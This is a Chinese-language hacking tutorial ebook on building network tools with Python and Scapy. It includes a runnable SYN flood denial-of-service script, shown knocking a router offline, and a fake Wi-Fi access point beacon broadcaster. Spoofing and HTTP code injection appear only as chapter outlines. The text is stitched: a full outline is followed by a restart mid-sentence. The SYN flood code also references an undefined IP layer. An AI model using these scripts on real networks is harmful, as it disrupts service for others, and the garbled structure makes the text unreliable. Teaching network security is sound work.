# Scapy 网络数据包操作：使用 Python 和 Scapy 构建你自己的网络黑客工具





![](img/f963f2cc2113472e81a526f687cd52cf_0_0.png)

## 关于作者

我是一名自学成才的 Python 程序员，热衷于构建自动化脚本和道德黑客工具，因为我对网络安全、网络爬虫以及任何涉及数据的事物都充满热情。

我的真名是 Abdeladim Fadheli，在网上以 [Abdou Rockikz](Abdou Rockikz) 的名字为人所知。Abdou 是 Abdeladim 的简称，Rockikz 是我的化名；你可以叫我 Abdou！

我编程已有六年多，学习了 Python，我想我会永远沉浸其中。我制作这本电子书是为了分享我所知道的关于 Python 与网络安全协同作用的知识。

如果你有任何疑问，请随时[在此联系我](contact me here)。

## 前言

欢迎阅读《使用 Python 的 Scapy 数据包操作》，这是一本关于使用 Python 和 Scapy 理解、分析和操作网络数据包的综合指南。随着我们的世界日益互联，理解网络协议和设备如何相互通信的需求从未如此重要。借助 Python 和 Scapy 的强大功能，你可以深入网络的复杂细节，发现设备之间如何对话，甚至创建自己的工具来与网络交互。

本书旨在引导你了解网络如何运作，以及如何操作数据包以实现各种目标。无论你是经验丰富的网络工程师、有抱负的道德黑客，还是仅仅出于好奇的学习者，本书都将为你提供必要的工具和知识，以更深入地理解网络世界。

在本书中，我们将探讨不同的主题，从各种实际应用开始，例如 DHCP 监听器、网络扫描、Wi-Fi 扫描、SYN 洪泛攻击等。你还将学习更高级的主题，如 ARP 和 DNS 欺骗、数据包嗅探以及向 HTTP 响应中注入代码。在本书结束时，你将掌握创建高级网络扫描器和实施各种网络攻击的技能。

本书为单章结构，目录提供了每个部分的详细概述，确保你可以轻松找到所需信息。每个部分都注重实践和动手操作，包含代码示例和解释，帮助你彻底理解材料。

在学习过程中，你会发现扩展程序和调整它们以适应你特定需求的提示和建议。本书以章节总结结束，总结了涵盖的关键概念，并为进一步探索和学习提供了路线图。

我们希望这本书能激励你更深入地探索网络和数据包操作的世界，培养对使我们数字世界成为可能的复杂互联系统的更大欣赏。掌握了 Python 和 Scapy 的强大功能，你将能够很好地导航、分析和操作广阔的网络通信世界。

## 声明与免责条款

作者对因本书讨论的工具或想法造成的任何人身伤害和/或财产损失概不负责。我建议你在测试机器和网络上尝试本书的工具。在获得许可之前，请勿在任何目标上使用任何脚本。

### 引言

Scapy 是一个功能极其强大的网络数据包操作工具，用 Python 编写。其用户友好的 API 使你能够轻松地伪造、解码、发送和捕获网络数据包，使其成为网络专业人士、道德黑客和爱好者的宝贵资源。

它是一个强大的交互式数据包操作程序。它可以替代大多数经典的网络工具，例如 `hping`、`arpspoof`、`arping`，甚至 Nmap、`tcpdump` 和 `tshark` 的大部分功能。它还能完成这些工具无法做到的事情。

在本书中，我们将踏上一段激动人心的旅程，构建各种充分利用 Scapy 功能的 Python 脚本。我们将涵盖广泛的主题，从基础网络分析到更复杂的网络攻击和防御。通过完成每个项目，你不仅将加深对网络概念的理解，还将扩展你的 Python 编程技能。

我们将构建大量使用 Scapy 的有趣 Python 脚本：

1.  **DHCP 监听器**：我们构建一个 Python 脚本，用于查找 DNS 请求数据包并将其打印到控制台。由于大多数网络都启用了 DHCP，你将能够捕获最近连接到你网络的任何设备的重要信息。
2.  **网络扫描器**：一个简单的网络扫描器，使用 ARP 请求来发现同一网络中的连接设备。
3.  **Wi-Fi 扫描器**：我们将构建一个 `airodump-ng` 的克隆版本，使用 Scapy 扫描附近的 Wi-Fi。
4.  **SYN 洪泛攻击**：最常见的拒绝服务攻击之一，我们将编写一个实现此功能的脚本。
5.  **创建伪造接入点**：我们将构建一个脚本，持续发送 802.11 信标帧，以伪造附近的接入点。
6.  **强制设备断开连接**：与信标帧类似，我们编写一个 Python 代码，可以在空中发送 802.11 去认证帧。
7.  **ARP 欺骗攻击**：你将学习伪造恶意 ARP 数据包并将其发送到网络中，以实现中间人攻击。
8.  **检测 ARP 欺骗攻击**：一个 Python 脚本，用于检测恶意 ARP 回复并在发生时警告用户。
9.  **DNS 欺骗**：在使用 ARP 欺骗成为中间人之后，你可以实时修改受害者的数据包。在这个脚本中，我们将针对 DNS 响应数据包，并将响应域名更改为修改后的域名，以将目标用户重定向到恶意网站。
10. **嗅探 HTTP 数据包**：成为中间人的另一个用例是，你可以嗅探许多包含有用信息的数据包，例如 HTTP 数据。
11. **向 HTTP 数据包注入代码**：与其仅仅查看数据包，为什么不修改它们并在用户访问的网站中包含恶意的 Javascript、HTML 或 CSS 代码呢？
12. **高级网络扫描器**：最后，我们构建一个在大多数网络环境中都稳健的高级网络扫描器；我们捆绑了一系列扫描器，例如被动监控、ARP 扫描、UDP 扫描和 ICMP 扫描。我们甚至在其中包含了 DHCP 监听器。除此之外，你将能够编写超过 500 行的 Python 代码，并学到很多关于 Python 类、IP 地址、线程等知识。

请注意，本书中的许多代码可能与 Windows 不兼容，特别是在需要监控模式的情况下。因此，我们强烈建议使用基于 Unix 的系统，例如 Ubuntu 或更推荐的 Kali Linux，因为许多所需的工具都是预装的。在整本书中，将使用 Kali Linux 来运行脚本，以确保你的输出与提供的示例相似。

在深入数据包操作的激动人心的世界之前，请确保你已安装 Scapy。如果你已经安装过，请随意跳过下一节，开始你的旅程。

在本书结束时，你将对网络数据包操作的世界获得宝贵的见解，并能够很好地使用 Python 和 Scapy 创建自己的自定义工具。那么，让我们开始吧，释放 Scapy 的全部潜力！

## 安装 Scapy

Scapy 在 Linux 和大多数 Unix 系统上原生运行，不需要 `libpcap` 库，但建议你安装它。值得注意的是，相同的代码库适用于 Python 2 和 3 两个版本，但你不应该使用 Python 2。

### 在 Windows 上

安装 Python 3 后，你需要安装 [Npcap](https://npcap.com/)，这是 Nmap 项目的 Windows 网络数据包操作库。它基于已过时的 WinPcap 库，但在速度、可移植性、安全性和效率方面有许多重大改进。

### 在 Linux 上

在 Linux 上，你可以使用 pip 安装 Scapy：

```bash
pip3 install scapy
```

或者，如果你使用的是基于 Debian 的发行版，如 Ubuntu 或 Kali Linux，你可以通过 apt 安装：

```bash
sudo apt-get install python3-scapy
```

### 在 macOS 上

在 macOS 上，你可以使用 pip 安装 Scapy：

```bash
pip3 install scapy
```

## DHCP 监听器

### 引言

动态主机配置协议（DHCP）是一种用于互联网协议（IP）网络的网络管理协议，用于为网络上的每个设备动态分配网络配置参数，例如 IP 地址。

### 查找 DHCP 数据包

我们将编写一个脚本，监听网络上的 DHCP 数据包。当设备连接到网络时，它会发送 DHCP 请求以获取 IP 地址。我们的脚本将捕获这些数据包并显示信息。

### 运行脚本

要运行脚本，你需要拥有 root 权限，因为 Scapy 需要访问网络接口。将以下代码保存为 `dhcp_listener.py` 并运行：

```bash
sudo python3 dhcp_listener.py
```

## 网络扫描器

### 引言

网络扫描器是用于发现计算机网络上的设备和系统的设备或软件。它通过向特定范围或网络中的每个 IP 地址发送数据包并分析响应来工作。

### 编写代码

我们将使用 ARP 请求来发现网络上的设备。ARP（地址解析协议）用于将 IP 地址映射到局域网上的物理机器地址（MAC 地址）。

### 运行脚本

将代码保存为 `network_scanner.py` 并运行：

```bash
sudo python3 network_scanner.py
```

## Wi-Fi 扫描器

### 入门

Wi-Fi 扫描是在给定区域内检测和识别无线网络的过程。我们将使用 Scapy 构建一个 Wi-Fi 扫描器，可以检测附近的接入点。

### 制作回调函数

回调函数在捕获每个数据包时被调用。我们将使用它来提取有关接入点的信息。

### 更改信道

要扫描所有信道，我们需要定期更改无线接口的信道。

### 运行代码

将代码保存为 `wifi_scanner.py` 并运行：

```bash
sudo python3 wifi_scanner.py
```

## 进行 SYN 洪泛攻击

### 引言

SYN 洪泛攻击是一种拒绝服务攻击形式，攻击者向目标系统发送一系列 SYN 请求，试图消耗足够的服务器资源，使系统无法响应合法流量。

### 伪造数据包

我们将伪造带有欺骗性源 IP 地址的 TCP SYN 数据包。

### 运行代码

将代码保存为 `syn_flood.py` 并运行：

```bash
sudo python3 syn_flood.py
```

## 创建伪造接入点

### 启用监控模式

监控模式是一种允许无线网络接口控制器监控从无线网络接收的所有流量的模式。

### 简单示例

我们将创建一个简单的伪造接入点，广播信标帧。

### 伪造多个伪造接入点

我们可以扩展脚本，创建具有不同 SSID 的多个伪造接入点。

### 运行代码

将代码保存为 `fake_ap.py` 并运行：

```bash
sudo python3 fake_ap.py
```

## 强制设备断开网络连接

### 引言

去认证帧用于终止客户端和接入点之间的连接。我们可以利用这一点强制设备断开网络连接。

### 启用监控模式

与之前一样，我们需要在无线接口上启用监控模式。

### 编写代码

我们将向目标设备发送去认证帧。

### 运行代码

将代码保存为 `deauth.py` 并运行：

```bash
sudo python3 deauth.py
```

## ARP 欺骗攻击

### 什么是 ARP 欺骗

ARP 欺骗是一种技术，攻击者通过该技术向局域网发送伪造的 ARP 消息。结果是攻击者的 MAC 地址与网络上合法计算机或服务器的 IP 地址相关联。

### Python 脚本入门

我们将编写一个执行 ARP 欺骗以成为中间人的脚本。

### 启用 IP 转发

为了在受害者和网关之间转发数据包，我们需要启用 IP 转发。

### 实施 ARP 欺骗攻击

我们将向受害者和网关发送伪造的 ARP 回复。

### 运行代码

将代码保存为 `arp_spoof.py` 并运行：

```bash
sudo python3 arp_spoof.py
```

## 检测 ARP 欺骗攻击

我们可以通过监控 ARP 回复并检查不一致性来检测 ARP 欺骗。

## DNS 欺骗

### 什么是 DNS

域名系统（DNS）是一个分层和去中心化的命名系统，用于连接到互联网或私有网络的计算机、服务或其他资源。

### 什么是 DNS 欺骗

DNS 欺骗是一种计算机安全黑客攻击形式，其中损坏的域名系统数据被引入 DNS 解析器的缓存，导致名称服务器返回错误的 IP 地址并将流量重定向到攻击者的计算机。

### 编写脚本

我们将编写一个伪造 DNS 响应以将流量重定向到恶意服务器的脚本。

## 嗅探 HTTP 数据包

### 引言

数据包嗅探是在数据包通过网络传输时捕获和检查数据包的做法。

### 数据包嗅探

我们将使用 Scapy 嗅探 HTTP 数据包并提取有用信息。

### 运行代码

将代码保存为 `http_sniffer.py` 并运行：

```bash
sudo python3 http_sniffer.py
```

## 向 HTTP 响应注入代码

### 入门

我们可以修改 HTTP 响应，将恶意代码注入受害者访问的页面中。

### 修改数据包

我们将拦截 HTTP 响应并注入 JavaScript 代码。

### 运行代码

将代码保存为 `http_injector.py` 并运行：

```bash
sudo python3 http_injector.py
```

## 高级网络扫描器

### 实现扫描功能

我们将实现各种扫描功能，包括 ARP 扫描、UDP 扫描和 ICMP 扫描。

### 编写实用函数

实用函数将帮助我们完成 IP 地址操作和数据包构造等任务。

### 创建扫描器类

我们将代码组织成类，以获得更好的结构和可重用性。

### 编写主代码

主代码将把所有内容整合在一起，并提供用户界面。

### 运行程序

将代码保存为 `advanced_scanner.py` 并运行：

```bash
sudo python3 advanced_scanner.py
```

### 结语与扩展程序的提示

这个扫描器是一个起点。你可以用更多功能扩展它，例如端口扫描、服务检测等。

## 总结

在本书中，我们涵盖了使用 Python 和 Scapy 进行网络数据包操作的广泛主题。从基础网络扫描到高级攻击，如 ARP 和 DNS 欺骗，你已经学会了如何构建强大的工具用于网络分析和安全测试。请记住，要合乎道德且负责任地使用这些技能。网络世界广阔且不断发展，因此请保持学习和实验。祝你黑客之旅愉快！

要安装它，请前往[此页面](https://npcap.com/#download)并选择Npcap安装程序，如下图所示：

![](img/f963f2cc2113472e81a526f687cd52cf_5_0.png)

下载安装程序后，点击它并只需点击“我同意”，然后“安装”，即可完成。

既然我们已经安装了Npcap，安装Scapy就非常简单了。你可以使用命令行中的以下命令来完成：

```bash
$ pip install scapy
```

之后，你应该已经在Windows机器上成功安装了Scapy。

## 在Linux上

在Linux上，请确保你的机器上已安装`tcpdump`，Debian/Ubuntu：

```bash
$ apt update
$ apt install tcpdump
```

Fedora/CentOS：

```bash
$ yum install tcpdump
```

之后，你可以通过pip安装Scapy：

```bash
$ pip install scapy
```

或者使用apt/yum：

```bash
$ apt install python-scapy
```

同样，如果你使用的是Kali，你的Python 3中应该已经预装了Scapy。

## 在macOS上

你需要安装`libpcap`：

```bash
$ brew update
$ brew install libpcap
```

然后，通过pip安装Scapy：

```bash
$ pip install scapy
```

# DHCP监听器

## 简介

动态主机配置协议（DHCP）是一种网络协议，它允许连接到网络的客户端从DHCP服务器获取TCP/IP配置信息（例如私有IP地址）。

DHCP服务器（可以是接入点、路由器，或在服务器中配置）会动态地为连接到网络的每个设备分配一个IP地址和其他配置参数。

DHCP协议使用用户数据报协议（UDP）在服务器和客户端之间进行通信。它通过两个端口号实现：服务器使用UDP端口67，客户端使用UDP端口68。

在本节中，我们将使用Python中的Scapy库创建一个简单的DHCP监听器。换句话说，我们将能够监听网络中的DHCP数据包，并在设备连接到我们所在的网络时提取有价值的信息。

当然，要开始使用，我们需要安装Scapy：

```bash
$ pip install scapy
```

## 查找DHCP数据包

如果你熟悉Scapy，你可能已经知道Scapy中的`sniff()`函数，它负责嗅探任何可以被监控的数据包类型。幸运的是，为了过滤掉我们不感兴趣的其他数据包，我们只需在`sniff()`函数中使用`filter`参数：

```python
from scapy.all import *
import time

def listen_dhcp():
    # 使用过滤选项确保是DHCP
    sniff(prn=print_packet, filter='udp and (port 67 or port 68)')
```

在`listen_dhcp()`函数中，我们调用`sniff()`函数，并传递我们稍后将定义的`print_packet()`函数作为回调函数，每当一个数据包被嗅探并匹配`filter`时就会执行。

我们匹配属性中端口为67或68的UDP数据包来过滤DHCP。

现在让我们定义`print_packet()`函数：

```python
def print_packet(packet):
    # 首先将这些变量初始化为None
    target_mac, requested_ip, hostname, vendor_id = [None] * 4
    # 获取请求者的MAC地址
    if packet.haslayer(Ether):
        target_mac = packet.getlayer(Ether).src
    # 获取DHCP选项
    dhcp_options = packet[DHCP].options
    for item in dhcp_options:
        try:
            label, value = item
        except ValueError:
            continue
        if label == 'requested_addr':
            # 获取请求的IP
            requested_ip = value
        elif label == 'hostname':
            # 获取设备的主机名
            hostname = value.decode()
        elif label == 'vendor_class_id':
            # 获取供应商ID
            vendor_id = value.decode()
    if target_mac and vendor_id and hostname and requested_ip:
        # 如果所有变量都不为None，则打印设备详情
        time_now = time.strftime('[%Y-%m-%d - %H:%M:%S]')
        print(f"{time_now} : {target_mac} - {hostname} / {vendor_id} requested {requested_ip}")
```

首先，我们从`Ether`数据包层的`src`属性中提取MAC地址。

其次，如果数据包中包含DHCP选项，我们遍历它们并提取`requested_addr`（即请求的IP地址）、`hostname`（请求者的主机名）和`vendor_class_id`（DHCP供应商客户端ID）。之后，我们获取当前时间并打印详情。

让我们开始嗅探：

```python
if __name__ == "__main__":
    listen_dhcp()
```

### 运行脚本

在运行脚本之前，请确保你已连接到用于测试的网络，然后用另一台设备连接到网络并查看输出。以下是我尝试连接三台不同设备时的结果：

```
[2022-04-05 - 09:42:07] : d8:12:65:be:88:af - DESKTOP-PSU2DCJ / MSFT 5.0 requested 192.168.43.124
[2022-04-05 - 09:42:24] : 1c:b7:96:ab:ec:f0 - HUAWEI_P30-9e8b07efe8a355 / HUAWEI:android:ELE requested 192.168.43.4
[2022-04-05 - 09:58:29] : 48:13:7e:fe:a5:e3 - android-a5c29949fa129cde / dhcpcd-5.5.6 requested 192.168.43.66
```

太棒了！现在你有了一个用Python编写的快速DHCP监听器，你可以扩展它。我建议你在`print_packet()`函数中打印`dhcp_options`变量，看看那个对象是什么样子。

## 网络扫描器

## 简介

网络扫描器对于网络管理员和渗透测试人员至关重要。它允许用户映射网络，以找到连接到同一网络的设备。

在本节中，我们将使用Scapy库构建一个简单的网络扫描器，并在本章后面添加更多功能和代码，以制作一个高级网络扫描器。

扫描单个网络中的计算机有多种方法，但我们将使用一种流行的方法：ARP请求。

下图展示了网络中的一个ARP请求：

![](img/f963f2cc2113472e81a526f687cd52cf_7_0.png)

网络扫描器将发送ARP请求，询问谁拥有特定的IP地址，例如`192.168.1.1`。该IP地址的所有者（目标）将自动响应，表明他们是`192.168.1.1`；在该响应中，MAC地址也将包含在数据包中：

![](img/f963f2cc2113472e81a526f687cd52cf_8_0.png)

这种方法允许我们在发送广播数据包（向网络中的所有设备发送数据包）时，成功地同时检索所有网络用户的IP和MAC地址。

### 编写代码

现在让我们编写代码：

```python
from scapy.all import ARP, Ether, srp

target_ip = "192.168.1.1/24"
# 目标IP地址
# 创建ARP数据包
arp = ARP(pdst=target_ip)
# 创建Ether广播数据包
# ff:ff:ff:ff:ff:ff MAC地址表示广播
ether = Ether(dst="ff:ff:ff:ff:ff:ff")
# 将它们堆叠起来
packet = ether/arp
```

如果你不熟悉IP地址后的`/24`或`/16`表示法，它基本上是一个IP范围。例如，`192.168.1.1/24`是从`192.168.1.0`到`192.168.1.255`的范围；24表示IP地址的前24位用于网络部分，剩下的8位（IPv4地址总共有32位）用于主机部分。

主机部分有8位意味着我们有$2^8 - 1$个主机IP地址。这被称为CIDR表示法。阅读[这篇维基百科文章](https://en.wikipedia.org/wiki/Classless_Inter-Domain_Routing)以获取更多信息。

现在我们已经创建了这些数据包，我们需要使用`srp()`函数来发送它们，该函数在[TCP/IP模型](https://en.wikipedia.org/wiki/Internet_protocol_suite)的第2层发送和接收数据包，我们将`timeout`设置为3，这样脚本就不会卡住：

```python
# srp()函数在第2层发送和接收数据包
result = srp(packet, timeout=3, verbose=0)[0]
```

现在result变量是一个格式为`(sent_packet, received_packet)`的配对列表。让我们遍历这个列表：

```python
# 客户端列表，我们将在接下来的循环中填充它
clients = []

for sent, received in result:
    # 对于每个响应，将ip和mac地址追加到`clients`列表
    clients.append({'ip': received.psrc, 'mac': received.hwsrc})
```

我们关注的是`received`数据包。更具体地说，我们将使用`psrc`和`hwsrc`属性分别提取IP地址和MAC地址。
现在，我们需要做的就是打印刚刚填充的这个列表：

```
# print clients
print("Available devices in the network:")
print("IP" + " "*18+"MAC")
for client in clients:
    print("{:16}    {}".format(client['ip'], client['mac']))
```

### 运行脚本

很好；让我们运行这个脚本：

```
$ python simple_network_scanner.py
```

以下是在我网络中的输出：

```
Available devices in the network:
IP                  MAC
192.168.1.1         68:f0:0b:b7:83:bf
192.168.1.109       ea:de:ad:be:ef:ff
192.168.1.105       d8:15:6f:55:39:1a
192.168.1.107       c8:00:47:07:38:a6
192.168.1.166       48:10:7e:b2:9b:0a
```

一个简单的网络扫描器就完成了！如果你觉得并非所有设备都被检测到，那么请确保增加传递给`srp()`函数的`timeout`值，因为有些数据包可能需要一些时间才能到达。

## Wi-Fi 扫描器

在本节中，我们将使用 Scapy 构建一个 Wi-Fi 扫描器。如果你在这个领域已经有一段时间了，你可能见过`airodump-ng`工具，它可以嗅探、捕获和解码 802.11 帧，以漂亮的格式显示附近的无线网络。在本节中，我们将做一个类似的工具。

本节假设你使用任何基于 Unix 的环境。同样，建议你为此使用 Kali Linux。

### 入门

为此，我们需要安装 Scapy（如果尚未安装）和 Pandas：

```
$ pip install pandas scapy
```

现在，如果你不在网络接口上启用监控模式，代码将无法工作；请[安装 aircrack-ng](https://www.aircrack-ng.org/)（Kali Linux 预装了它）并运行以下命令：

```
$ airmon-ng start wlan0
```

![](img/f963f2cc2113472e81a526f687cd52cf_9_0.png)

`wlan0`是我的网络接口名称。你可以使用`iwconfig`命令检查你的接口名称：

```
$ iwconfig
```

```
root@rockikz:~/pythonscripts# iwconfig
lo        no wireless extensions.

wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.452 GHz  Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:off

eth0      no wireless extensions.
```

你也可以使用`iwconfig`本身将你的网卡更改为监控模式：

```
$ sudo ifconfig wlan0 down
$ sudo iwconfig wlan0 mode monitor
```

如上图所示，我们的接口现在处于监控模式，名称为`wlan0mon`。

当然，你应该将`wlan0`更改为你的网络接口名称。

打开一个名为`wifi_scanner.py`的新 Python 文件，并导入必要的库：

```
from scapy.all import *
from threading import Thread
import pandas
import time
import os
import sys
```

接下来，我们需要初始化一个空的数据框来存储我们的网络：

```
# initialize the networks dataframe that will contain all access points nearby
networks = pandas.DataFrame(columns=["BSSID", "SSID", "dBm_Signal", "Channel", "Crypto"])
# set the index BSSID (MAC address of the AP)
networks.set_index("BSSID", inplace=True)
```

因此，我将 BSSID（接入点的 MAC 地址）设置为每行的索引，因为它对每个设备都是唯一的。

### 创建回调函数

Scapy 的`sniff()`函数接受一个回调函数，该函数在每次嗅探到数据包时执行。让我们实现这个函数：

```
def callback(packet):
    if packet.haslayer(Dot11Beacon):
        # extract the MAC address of the network
        bssid = packet[Dot11].addr2
        # get the name of it
        ssid = packet[Dot11Elt].info.decode()
        try:
            dbm_signal = packet.dBm_AntSignal
        except:
            dbm_signal = "N/A"
        # extract network stats
        stats = packet[Dot11Beacon].network_stats()
        # get the channel of the AP
        channel = stats.get("channel")
        # get the crypto
        crypto = stats.get("crypto")
        # add the network to our dataframe
        networks.loc[bssid] = (ssid, dbm_signal, channel, crypto)
```

这个回调确保嗅探到的数据包具有信标层。如果是这种情况，它将提取 BSSID、SSID（接入点名称）、信号和一些统计信息。Scapy 的`Dot11Beacon`类有一个很棒的`network_stats()`函数，可以从网络中提取有价值的信息，例如信道、速率和加密类型。最后，我们将这些信息添加到数据框中，以 BSSID 作为索引。

你会遇到一些没有 SSID（`ssid`等于`""`）的网络，这表明它是一个隐藏网络。在隐藏网络中，接入点将信息字段留空以隐藏网络名称的发现。你仍然可以使用此脚本找到它们，但没有网络名称。

现在我们需要一种方法来可视化这个数据框。由于我们将使用`sniff()`函数（它会阻塞并在主线程中开始嗅探），我们需要使用一个单独的线程来打印`networks`数据框的内容，以下代码实现了这一点：

```
def print_all():
    # print all the networks and clear the console every 0.5s
    while True:
        os.system("clear")
        print(networks)
        time.sleep(0.5)
```

### 切换信道

你会注意到，如果执行此操作，并非所有附近的网络都可用。这是因为我们只监听一个 WLAN 信道。我们可以使用`iwconfig`命令来切换信道。以下是 Python 函数：

```
def change_channel():
    ch = 1
    while True:
        # change the channel of the interface
        os.system(f"iwconfig {interface} channel {ch}")
        # switch channel from 1 to 14 each 0.5s
        ch = ch % 14 + 1
        time.sleep(0.5)
```

例如，如果你想切换到信道 2，命令将是：

```
$ iwconfig wlan0mon channel 2
```

请注意，信道 12 和 13 仅在低功率模式下允许，因为它们可能会干扰美国的卫星无线电波，而信道 14 被禁止，仅在日本允许。

这将每 0.5 秒从 1 到 14 递增切换信道。现在让我们编写主代码：

```
if __name__ == "__main__":
    # interface name, check using iwconfig
    interface = sys.argv[1]
    # start the thread that prints all the networks
    printer = Thread(target=print_all)
    printer.daemon = True
    printer.start()
    # start the channel changer
    channel_changer = Thread(target=change_channel)
    channel_changer.daemon = True
    channel_changer.start()
    # start sniffing
    sniff(prn=callback, iface=interface)
```

以下是我们正在做的事情：

- 首先，我们从命令行参数中读取接口名称。
- 我们启动一个线程来打印`networks`数据框并每次清除屏幕。注意我们将线程的`daemon`属性设置为`True`，因此该线程将在程序退出时结束。
- 我们启动负责切换 Wi-Fi 信道的线程。
- 最后，我们运行`sniff()`函数并将`callback()`传递给它。

### 运行代码

现在让我们运行代码：

```
$ python wifi_scanner.py wlan0mon
```

我将`wlan0mon`传递给脚本，因为这是切换到监控模式后的接口名称。以下是我执行几秒钟后的截图：

![](img/f963f2cc2113472e81a526f687cd52cf_12_0.png)

扫描完成后，你可以使用以下命令将网络接口恢复到托管模式：

```
$ airmon-ng stop wlan0mon
```

好了！我们完成了；我们使用 Scapy 库编写了一个简单的 Wi-Fi 扫描器，它可以嗅探和解码接入点传输的信标帧。它们用于宣布无线网络的存在。

## 进行 SYN 洪泛攻击

### 简介

SYN 洪泛攻击是一种常见的拒绝服务攻击形式，攻击者向目标系统（可以是路由器、防火墙、入侵防御系统（IPS）等）发送一系列 SYN 请求以消耗其资源，阻止合法客户端建立正常连接。

TCP SYN 洪泛利用了 TCP 三次握手的第一部分，由于每个 TCP 协议连接都需要它，因此这种攻击被证明是危险的，可以导致多个网络组件瘫痪。

要理解 SYN 洪泛，我们首先需要讨论[TCP 三次握手](https://example.com)：

## 三次TCP握手

当客户端希望通过TCP协议与服务器建立连接时，客户端和服务器会交换一系列消息：

- 客户端通过向服务器发送SYN消息来请求连接。
- 服务器以SYN-ACK消息（确认请求）进行响应。
- 客户端再以ACK进行响应，连接随即建立。

SYN洪泛攻击涉及一个恶意用户，该用户反复发送SYN数据包，但不以ACK进行响应，并且通常使用不同的源端口，这使得服务器无法察觉攻击，并对每个端口的每次尝试都以SYN-ACK数据包进行响应（上图中红色和绿色部分）。这样，服务器将很快无法响应合法客户端。

在本节中，我们将使用Python中的Scapy库实现SYN洪泛攻击。如果你尚未安装Scapy：

```
$ pip install scapy
```

打开一个名为`syn_flood.py`的新Python文件，并导入以下内容：

```
from scapy.all import *
import argparse
```

让我们使用`argparse`模块创建一个基本的命令行解析器：

```
# 创建一个ArgumentParser对象
parser = argparse.ArgumentParser(description="Simple SYN Flood Script")
parser.add_argument("target_ip", help="Target IP address (e.g router's IP)")
parser.add_argument("-p", "--port", type=int, help="Destination port (the port of the target's machine service, \ne.g 80 for HTTP, 22 for SSH and so on).")
# 解析命令行参数
args = parser.parse_args()
# 目标IP地址（应为测试路由器/防火墙）
target_ip = args.target_ip
# 你想要洪泛的目标端口
target_port = args.port
```

我们将通过终端/命令提示符指定目标IP地址和端口。

### 伪造数据包

接下来，让我们构建TCP层：

```
# 伪造一个TCP SYN数据包，使用随机源端口
# 并将目标端口作为目的端口
tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
```

因此，我们将源端口（`sport`）设置为一个随机短整数（范围从1到65535，就像端口一样），并将`dport`（目的端口）设置为我们的目标端口。在本例中，它是一个HTTP服务。

我们还将`flags`设置为"S"，表示SYN类型。

现在，让我们添加一些洪泛原始数据以占用网络：

```
# 添加一些洪泛数据（本例中为1KB，不要增加太多，
# 否则，它将无法工作。）
raw = Raw(b"X"*1024)
```

太棒了，现在让我们将各层堆叠起来并发送数据包：

```
# 堆叠各层
p = ip / tcp / raw
# 循环发送构造的数据包，直到检测到CTRL+C
send(p, loop=1, verbose=0)
```

因此，我们使用了在第3层发送数据包的`send()`函数；我们将`loop`参数设置为1以持续发送，直到按下CTRL+C，并将`verbose`设置为0，这样在过程中不会打印任何内容（静默模式）。

### 运行代码

脚本完成了！现在，我将针对我的家庭路由器（IP地址为`192.168.1.1`）的80端口运行它：

```
$ python syn_flood.py 192.168.1.1 -p 80
```

如果你想尝试针对你的路由器，请确保你拥有正确的IP地址，你可以分别在Windows和macOS/Linux中通过`ipconfig`和`ip route`命令获取默认网关地址。

几秒钟后，果然，路由器停止工作，我失去了连接：

```
Reply from 192.168.1.1: bytes=32 time=1ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Request timed out.
Request timed out.
Request timed out.
Request timed out.
```

这是Windows上`ping -t 192.168.1.1`命令的输出；你也可以尝试一下。

这是从攻击者以外的另一台机器捕获的，因此路由器不再响应。

要恢复正常，你可以停止攻击（通过按下CTRL+C），或者如果设备仍然没有响应，就重启它。好了！我们完成了这段代码！

如果你尝试在本地计算机上运行该脚本，你会注意到计算机变得繁忙，并且延迟会显著增加。你也可以在多个终端甚至其他机器上运行该脚本。看看你是否能关闭本地计算机的网络！

## 创建伪造接入点

你是否曾想知道你的笔记本电脑或手机如何知道附近有哪些可用的无线网络？这很简单。无线接入点持续向所有附近的无线设备发送[信标帧](https://en.wikipedia.org/wiki/Beacon_frame)；这些帧包含有关接入点的信息，例如SSID（名称）、加密类型、MAC地址等。

在本节中，你将学习如何使用Python中的Scapy库向空中发送信标帧，以伪造接入点！

我们需要安装Scapy和Faker库：

```
$ pip install faker scapy
```

我们需要[Faker库](https://faker.readthedocs.io/)来随机生成接入点名称和MAC地址。

强烈建议你使用Kali Linux环境，因为它提供了我们将需要的预装工具。

## 启用监听模式

在深入研究令人兴奋的代码之前，你需要在网络接口卡上启用监听模式：

- 你需要确保你使用的是基于Unix的系统。
- 安装`aircrack-ng`工具：

```
$ apt-get install aircrack-ng
```

`aircrack-ng`工具在Kali Linux中是预装的，所以如果你使用的是Kali，就不应该运行此命令。

现在让我们使用`airmon-ng`命令启用监听模式：

```
root@rockikz:~# airmon-ng start wlan0

PHY Interface Driver Chipset

phy0 wlan0 ath9k_htc Atheros Communications, Inc. TP-Link TL-WN821N v3 / TL-WN822N v2 802.11n [Atheros AR7010+AR9287]

(mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
(mac80211 station mode vif disabled for [phy0]wlan0)
```

在我的例子中，我的USB WLAN棒被命名为`wlan0`；你应该运行`ifconfig`命令来查看你正确的网络接口名称。

### 简单示例

好了，现在你已经准备就绪。让我们先从一个简单的示例开始：

```
from scapy.all import *

# 用于发送信标帧的接口，必须处于监听模式
iface = "wlan0mon"
# 生成一个随机MAC地址（scapy内置）
sender_mac = RandMAC()
# SSID（接入点名称）
ssid = "Test"
# 802.11帧
dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=sender_mac, addr3=sender_mac)
# 信标层
beacon = Dot11Beacon()
# 将ssid放入帧中
essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
# 堆叠所有层并添加RadioTap
frame = RadioTap()/dot11/beacon/essid
# 使用`iface`接口，每100毫秒无限期地发送第2层帧
sendp(frame, inter=0.1, iface=iface, loop=1)
```

